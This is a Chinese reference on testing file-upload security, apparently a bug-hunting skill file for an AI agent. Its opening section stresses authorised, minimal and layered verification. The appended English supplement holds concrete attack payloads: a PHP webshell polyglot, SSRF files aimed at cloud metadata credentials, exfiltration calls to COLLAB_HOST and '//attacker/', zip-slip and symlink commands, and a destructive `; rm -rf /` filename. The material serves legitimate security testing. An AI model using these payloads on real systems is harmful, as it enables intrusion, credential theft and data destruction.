# 文件上传验证参考

## 分层观察

| 层级 | 记录 | 不能直接推导 |
|---|---|---|
| 接收 | 原始文件名、声明 MIME、实际字节、响应 | 接收成功不等于允许执行 |
| 存储 | 对象 ID、重命名、存储位置、权限 | 已存储不等于公开或可执行 |
| 访问 | 最终 URL、身份、Content-Type/Disposition、正文 | 可下载可能是业务预期 |
| 解析 | 处理组件/版本、转换前后内容、可验证结果 | 扩展名或 Magic Bytes 不证明处理器已执行 |
| 边界 | 对象授权、受控路径、预期允许类型 | 绕过前端校验不等于后端漏洞 |

先用带唯一标记的普通文本验证上传与取回链，记录内容哈希和清理方式。检查 MIME、扩展名和文件头时一次只改一个因素，避免将多个变化的结果混为同一原因。

## 类型与处理器

`.php`、`.phtml`、`.aspx`、`.jsp` 等是否执行，取决于实际 Web handler、存储目录、映射及版本配置；不能把一张扩展名表当成通用执行清单。Python/Ruby 文件通常也需要 CGI 或其他明确执行路径。

Magic Bytes 只提供格式线索，不能证明文件完整合法或无主动内容。图片重编码、文档转换、压缩解包与杀毒扫描属于不同处理链，逐项取证。

仅在脚本执行验证明确获准时使用固定算术或静态标记。避免 `phpinfo()`，它可能泄露配置、环境和凭据；不需要 WebShell 来证明解析。

## 解析差异的前提

Apache 多扩展名、旧 IIS 分号/路径行为、Nginx 与 FastCGI 路径处理都依赖具体版本和 handler 配置。`cgi.fix_pathinfo=1` 单独不足以证明任意文件按 PHP 执行；现代默认配置与历史漏洞示例可能不同。

记录实际栈、版本、请求路径和解析结果；未知时写未知，不套旧教程直接报漏洞。多格式文件、HTML/SVG 渲染和 XSS 验证需要相应内容许可，禁止把主动内容上传给真实用户。

## 路径与覆盖

仅对明确获准、可清理的测试目录验证文件名规范化、解压穿越或同名覆盖。不要用系统配置、计划任务、现有源码或用户文件作“最小证明”。记录对象、初态、备份/清理与最终结果。

## 依据与关联

- [OWASP File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)：扩展名、内容、存储、权限及处理流程的多层防护。
- [路径穿越](../hunt-path-traversal/SKILL.md)
- [XSS](../hunt-xss/SKILL.md)

<!-- supplementary-reference:start -->

---

## 补充参考资料

> 改编自 [elementalsouls/Claude-BugHunter](https://github.com/elementalsouls/Claude-BugHunter/tree/f2fbee552cee50e7154e843220fed447db42cd98)，按 CC BY 4.0 提供；许可与署名见 `licenses/Claude-BugHunter-CC-BY-4.0.txt` 与 `licenses/Claude-BugHunter-NOTICE.txt`。本节经过标题与引用适配，不表示原作者认可本项目。

### 来源 SKILL.md 正文

### 9. FILE UPLOAD

#### Content-Type Bypass
```
filename=shell.php, Content-Type: image/jpeg  → server trusts Content-Type
filename=shell.phtml, shell.pHp, shell.php5   → extension variants
```

#### File Upload Bypass Techniques (10 techniques)

| Attack | How | Prevention |
|---|---|---|
| Extension bypass | `shell.php.jpg`, `shell.pHp`, `shell.php5` | Allowlist + extract final extension |
| Null byte | `shell.php%00.jpg` | Sanitize null bytes |
| Double extension | `shell.jpg.php` | Only allow single extension |
| MIME spoof | Content-Type: image/jpeg with .php body | Validate magic bytes, not MIME header |
| Magic bytes prefix | Prepend `GIF89a;` to PHP code | Parse whole file, not just header |
| Polyglot | Valid as JPEG and PHP | Process as image lib, reject if invalid |
| SVG JavaScript | `<svg onload="...">` | Sanitize SVG or disallow entirely |
| XXE in DOCX | Malicious XML in Office ZIP | Disable external entities |
| ZIP slip | `../../../etc/passwd` in archive | Validate extracted paths |
| Filename injection | `; rm -rf /` in filename | Sanitize + use UUID names |

#### Magic Bytes Reference

| Type | Hex |
|---|---|
| JPEG | `FF D8 FF` |
| PNG | `89 50 4E 47 0D 0A 1A 0A` |
| GIF | `47 49 46 38` |
| PDF | `25 50 44 46` |
| ZIP/DOCX/XLSX | `50 4B 03 04` |

#### Stored XSS via SVG
```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.domain)</script>
</svg>
```

---

### ImageMagick / FFmpeg Exploitation

#### ImageMagick SSRF / File Read (ImageTragick family + modern variants)
```bash
# Upload this as a .mvg or rename to .jpg/.png (magic bytes bypass)
# MVG SSRF payload — fetches internal URL during processing
cat > /tmp/ssrf.mvg << 'EOF'
push graphic-context
viewbox 0 0 640 480
fill 'url(http://169.254.169.254/latest/meta-data/iam/security-credentials/)'
pop graphic-context
EOF

# SVG SSRF (ImageMagick processes SVG remotely)
cat > /tmp/ssrf.svg << 'EOF'
<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <image xlink:href="http://COLLAB_HOST/imagemagick-ssrf" width="200" height="200"/>
</svg>
EOF

# WebP/AVIF processing bugs (modern surface — CVE-2023-4863)
# Upload a crafted WebP file targeting libwebp heap overflow
# Use: https://github.com/mistymntncop/CVE-2023-4863 PoC
```

#### FFmpeg SSRF via HLS Playlist
```bash
# FFmpeg processes m3u8 playlists and fetches referenced segments
cat > /tmp/ssrf.m3u8 << 'EOF'
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
http://169.254.169.254/latest/meta-data/iam/security-credentials/
#EXT-X-ENDLIST
EOF

# Also works with concat demuxer
cat > /tmp/concat.txt << 'EOF'
ffconcat version 1.0
file 'http://COLLAB_HOST/ffmpeg-ssrf'
EOF

# Test: upload .m3u8 or video file to any video processing endpoint
```

---

### Headless Chrome / PDF Generator SSRF

#### HTML → PDF Converter Attacks
```bash
# Target: invoice generators, report exporters, screenshot services
# Inject HTML that causes headless Chrome to fetch internal resources

# SSRF via CSS import
PAYLOAD='<html><head><style>@import url("http://169.254.169.254/latest/meta-data/");</style></head><body>test</body></html>'

# SSRF via HTML iframe
PAYLOAD='<html><body><iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="1000" height="1000"></iframe></body></html>'

# Local file read
PAYLOAD='<html><body><iframe src="file:///etc/passwd" width="1000" height="1000"></iframe></body></html>'

# JavaScript execution (if sandbox not enforced)
PAYLOAD='<html><body><script>
fetch("http://COLLAB_HOST/chrome-rce?d=" + encodeURIComponent(document.documentElement.innerHTML));
</script></body></html>'

# Test: submit HTML to any /generate-pdf, /export, /screenshot, /report endpoint
curl -s -X POST "https://$TARGET/api/generate-pdf" \
  -H "Content-Type: application/json" \
  -d "{\"html\": \"$PAYLOAD\"}"
```

---

### Archive Extraction Attacks (Zip Slip / Symlink)

```bash
# Zip Slip — path traversal via archive filenames
pip3 install evilarc
python3 evilarc.py shell.php -o unix -p "../../../var/www/html/" -d 5 -f /tmp/zipslip.zip

# Symlink attack — archive contains symlink to sensitive file
mkdir -p /tmp/sym_attack
ln -s /etc/passwd /tmp/sym_attack/innocent.txt
zip -ry /tmp/symlink.zip /tmp/sym_attack/

# TAR symlink attack
tar --create --file=/tmp/symlink.tar --dereference /tmp/sym_attack/

# Test: upload to any /import, /extract, /unzip endpoint
curl -s -X POST "https://$TARGET/api/import" \
  -F "file=@/tmp/zipslip.zip"
```

---

### Related Skills & Chains

- **`hunt-rce`** — File upload is the most common path to RCE on classic PHP/JSP/ASPX stacks once you find a directly-served upload directory or a deserializer-fed processor. Chain primitive: polyglot `GIF89a;<?php system($_GET['c']);?>` bypasses magic-byte check + `.phtml` extension bypasses allowlist → `GET /uploads/shell.phtml?c=id` → RCE; or PHP `phar://` upload to a sink calling `file_exists()` on the attacker-controlled path → PHP object deserialization → RCE.
- **`hunt-xxe`** — Office formats (DOCX/XLSX/PPTX), SVGs, and SOAP attachments are XML inside a ZIP — every upload-and-parse feature is a latent XXE candidate. Chain primitive: upload DOCX whose `[Content_Types].xml` or `word/document.xml` includes a parameter-entity DTD pointing at attacker-controlled DTD → blind XXE OOB file read → exfil `/etc/passwd` or `web.config` via the document parser.
- **`hunt-xss`** — SVGs, HTML files, and PDFs uploaded then served on the same origin are stored-XSS factories. Chain primitive: upload SVG with `<script>fetch('//attacker/?'+document.cookie)</script>` → victim views attachment at `app.target.com/uploads/x.svg` (same origin, not sandboxed) → cookie theft → ATO via session hijack.
- **`hunt-ssrf`** — Image-processing libraries (ImageMagick, ffmpeg) fetch remote URLs from inside the uploaded file. Chain primitive: upload an SVG/MVG with `<image xlink:href="http://169.254.169.254/latest/meta-data/iam/security-credentials/">` or ffmpeg `concat:http://internal/...` → SSRF to AWS IMDS → cloud creds; the ImageTragick CVE-2016-3714 family is still alive on legacy farms.
- **`security-arsenal`** — Reach for the file-upload bypass tree: 10-row extension/MIME/magic-byte bypass table (double-ext, null-byte, case variants, `.phtml`/`.phar`/`.php5`/`.pht`, `.htaccess` upload to re-enable handlers, `web.config` upload on IIS), SVG/MVG/SVGZ payloads, DOCX-XXE templates, ZIP-slip path traversal in archives, polyglot generators.
- **`triage-validation`** — Apply the Reproducibility Gate. A file successfully uploaded but never served, never executed, never parsed by anything is not a finding — it's a write-only blob. Critical RCE requires the actual `whoami` round-trip from the uploaded shell; stored XSS requires the popup firing in a victim browser, not just the file existing on disk.

### 来源 reference.md 正文

文件上传绕过方法与框架差异参考。来源宿主另附深度 payload 文档，未随本仓库分发。

### 扩展名绕过速查

| 语言/框架 | 可执行扩展名 |
|-----------|-------------|
| PHP | `.php` `.php3` `.php4` `.php5` `.php7` `.pht` `.phtml` `.phar` `.inc` |
| ASP.NET | `.aspx` `.ashx` `.asmx` `.asp` `.cer` `.cshtml` |
| Java | `.jsp` `.jspx` `.jsw` `.jsv` `.jspf` `.war` |
| Python | `.py` (CGI) |
| Ruby | `.rb` (CGI) |
| Perl | `.pl` `.cgi` |
| Node.js | 通常不直接执行上传文件 |

### 文件头/Magic Bytes

```
GIF:    GIF87a / GIF89a
PNG:    \x89PNG\r\n\x1a\n
JPEG:   \xFF\xD8\xFF
PDF:    %PDF-
ZIP:    PK\x03\x04

# 图片马构造
GIF89a<?php phpinfo(); ?>
# 或用 exiftool 注入 Comment
exiftool -Comment='<?php phpinfo(); ?>' image.jpg
mv image.jpg image.php.jpg
```

### 解析差异（Apache / Nginx / IIS）

| 服务器 | 解析特性 |
|--------|----------|
| Apache | 多扩展名从右到左解析（`file.php.xxx` 若 xxx 未知则按 php 解析） |
| Nginx | `cgi.fix_pathinfo=1` → `/uploads/image.jpg/x.php` 按 PHP 执行 |
| IIS | 分号截断 `file.asp;.jpg`；冒号流 `file.asp::$DATA` |

### 链接

- 深度 payload：来源宿主私有文档，未随本仓库分发
- 路径穿越联动：`hunt-path-traversal/SKILL.md`
- XSS 联动：`hunt-xss/SKILL.md`

<!-- supplementary-reference:end -->
